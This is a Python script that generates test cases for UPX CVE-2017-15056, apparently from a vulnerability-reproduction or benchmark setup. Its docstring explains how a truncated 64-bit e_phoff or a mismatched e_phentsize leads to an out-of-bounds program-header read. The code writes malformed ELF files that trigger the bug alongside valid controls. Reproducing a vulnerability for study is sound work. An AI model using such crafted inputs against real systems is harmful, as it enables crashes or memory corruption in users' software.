#!/usr/bin/env python3
"""Generate the invariant-probing cases for upx.cve-2017-15056.

Usage: python3 elfhdr_make_cases.py OUTDIR TEMPLATE64 TEMPLATE32 [POC1 POC2 POC3]

The defect is in PackLinuxElf{32,64}::unpack / PackLinuxElf{32,64}help1: the
program-header table pointer phdri = file_image + e_phoff and the count
c_phnum = e_phnum are taken from the ELF header without validating e_phoff
against the file.  In help1 (ET_EXE branch) the image is read with
len = (e_phoff + e_phnum*e_phentsize) truncated to 32-bit unsigned, so a
64-bit e_phoff whose low 32 bits are small makes file_image small while
phdri = file_image + e_phoff points far past it; unpack() then scans
phdri[0..c_phnum-1].p_type out of bounds.

Each case is a copy of a VALID upx-packed template with one or two Elf header
fields overwritten, so a case differs from a decompressible file by exactly
the field under test.  TEMPLATE64/TEMPLATE32 are valid upx-3.91 packed ELF
binaries (amd64 and i386).  The three dataset POCs are copied unchanged when
given.  All cases are driven by `upx.out -d`, which is in scope.

Cases (prefix c_):
  c_valid64      template, unchanged                       -> in bounds, OK
  c_poc64_hi     e_phoff = 0x100000000040 (low32=0x40)     -> wild phdri read
  c_poc64_ents   e_phentsize = 184 (!= 56), help1 returns  -> stale/NULL phdri
  c_phnum0_64    e_phnum = 0                               -> zero-length scan
  c_eofphoff64   e_phoff = 0x90000 (> file, no truncation) -> readx rejects
  c_valid32      template, unchanged                       -> in bounds, OK
  c_poc32_ents   e_phentsize = 99 (!= 32), help1 returns   -> stale/NULL phdri
  c_poc1/2/3     the dataset POCs, unchanged (consistency)

The 64-bit truncation mechanism (c_poc64_hi) has no 32-bit twin reachable
by input: for ELFCLASS32 the header e_phoff is a 32-bit field, so
len = e_phoff + e_phnum*e_phentsize does not truncate and phdri stays inside
the image on the ET_EXE branch.  The 32-bit sibling that an input reaches is
the e_phentsize-mismatch early return (c_poc32_ents), the twin of c_poc64_ents.
"""
import struct
import sys
from pathlib import Path

# Elf64_Ehdr/Elf32_Ehdr field offsets after e_ident[16].
OFF = {  # name: (offset_from_start, struct_fmt)
    "e_phoff64": (16 + 2 + 2 + 4 + 8, "<Q"),   # after e_type,e_machine,e_version,e_entry
    "e_phentsize64": (16 + 2 + 2 + 4 + 8 + 8 + 8 + 4 + 2, "<H"),  # e_ehsize then e_phentsize
    "e_phnum64": (16 + 2 + 2 + 4 + 8 + 8 + 8 + 4 + 2 + 2, "<H"),
    "e_phoff32": (16 + 2 + 2 + 4 + 4, "<I"),
    "e_phentsize32": (16 + 2 + 2 + 4 + 4 + 4 + 4 + 4 + 2, "<H"),
    "e_phnum32": (16 + 2 + 2 + 4 + 4 + 4 + 4 + 4 + 2 + 2, "<H"),
}


def patch(data, field, value):
    off, fmt = OFF[field]
    b = bytearray(data)
    struct.pack_into(fmt, b, off, value)
    return bytes(b)


def main():
    outdir = Path(sys.argv[1])
    t64 = Path(sys.argv[2]).read_bytes()
    t32 = Path(sys.argv[3]).read_bytes()
    pocs = sys.argv[4:7]
    outdir.mkdir(parents=True, exist_ok=True)
    cases = {}
    cases["c_valid64"] = t64
    cases["c_poc64_hi"] = patch(t64, "e_phoff64", 0x100000000040)
    cases["c_poc64_ents"] = patch(t64, "e_phentsize64", 184)
    cases["c_phnum0_64"] = patch(t64, "e_phnum64", 0)
    cases["c_eofphoff64"] = patch(t64, "e_phoff64", 0x90000)
    cases["c_valid32"] = t32
    cases["c_poc32_ents"] = patch(t32, "e_phentsize32", 99)
    for i, p in enumerate(pocs, 1):
        if p:
            cases[f"c_poc{i}"] = Path(p).read_bytes()
    for name, blob in cases.items():
        (outdir / name).write_bytes(blob)
    print(f"wrote {len(cases)} cases to {outdir}: {', '.join(cases)}")


if __name__ == "__main__":
    main()
